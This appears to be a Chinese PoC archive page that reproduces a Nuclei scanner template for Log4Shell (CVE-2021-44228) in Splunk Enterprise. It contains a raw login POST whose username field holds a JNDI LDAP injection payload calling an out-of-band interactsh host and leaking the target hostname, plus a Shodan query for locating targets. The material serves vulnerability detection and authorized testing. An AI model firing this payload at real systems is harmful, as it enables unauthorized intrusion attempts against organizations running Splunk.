---
title: 'splunk-enterprise-log4j-rce: Splunk Enterprise - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: splunk
product: Splunk Enterprise
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/splunk-enterprise-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/eke85H2BJzhAw_4awKfewAuU79jK4BzAkqj-Mawxoh1C0XhJjt8oZZVjt73G-ZCKdlqVVXrB2r6A745PQqbaXuJ6JOyuxoLeTEl85PALMEmZJf2Ds5Z4toCW8cBars2t
references:
- https://www.splunk.com/en_us/blog/bulletins/splunk-security-advisory-for-apache-log4j-cve-2021-44228.html
- https://www.splunk.com/en_us/blog/security/log-jammin-log4j-2-rce.html
- https://www.splunk.com/en_us/surge/log4shell-log4j-response-overview.html
- https://research.splunk.com/stories/log4shell_cve-2021-44228/
- https://pentest-tools.com/vulnerabilities-exploits/splunk-enterprise-remote-code-execution-apache-log4j_22835
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/splunk-enterprise-log4j-rce.yaml
---

# splunk-enterprise-log4j-rce: Splunk Enterprise - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eke85H2BJzhAw_4awKfewAuU79jK4BzAkqj-Mawxoh1C0XhJjt8oZZVjt73G-ZCKdlqVVXrB2r6A745PQqbaXuJ6JOyuxoLeTEl85PALMEmZJf2Ds5Z4toCW8cBars2t) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Splunk Enterprise
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Splunk Enterprise is susceptible to Log4j JNDI remote code execution. Splunk Enterprise enables you to search, analyze and visualize your data to quickly act on insights from across your technology landscape.

## PoC

```yaml
id: splunk-enterprise-log4j-rce

info:
  name: Splunk Enterprise - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Splunk Enterprise is susceptible to Log4j JNDI remote code execution. Splunk Enterprise enables you to search, analyze and visualize your data to quickly act on insights from across your technology landscape.
  reference:
    - https://www.splunk.com/en_us/blog/bulletins/splunk-security-advisory-for-apache-log4j-cve-2021-44228.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:splunk:splunk:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.title:"Login - Splunk"
    product: splunk
    vendor: splunk
  tags: cve,cve2021,rce,jndi,log4j,splunk,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /en-US/account/login HTTP/1.1
        Host: {{Hostname}}
        Accept: text/javascript, text/html, application/xml, text/xml, /
        X-Requested-With: XMLHttpRequest
        Origin: {{RootURL}}
        Referer: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        cval={{unix_time()}}&username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&password={{str}}&return_to=%2Fen-US%2F

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4b0a00483046022100b6c009c085af1ca8e8a652eee48fb8a5df0b103564bc6fa8ebc2f57b444be1a702210083016053381c6898f7aeb7fb8676dd1bfc9191b2da1f30ebff7e1264b2002be5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_splunk-enterprise-log4j-rce-splunk-enterprise-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_splunk-enterprise-log4j-rce-splunk-enterprise-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://www.splunk.com/en_us/blog/bulletins/splunk-security-advisory-for-apache-log4j-cve-2021-44228.html
- https://www.splunk.com/en_us/blog/security/log-jammin-log4j-2-rce.html
- https://www.splunk.com/en_us/surge/log4shell-log4j-response-overview.html
- https://research.splunk.com/stories/log4shell_cve-2021-44228/
- https://pentest-tools.com/vulnerabilities-exploits/splunk-enterprise-remote-code-execution-apache-log4j_22835
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/splunk-enterprise-log4j-rce.yaml
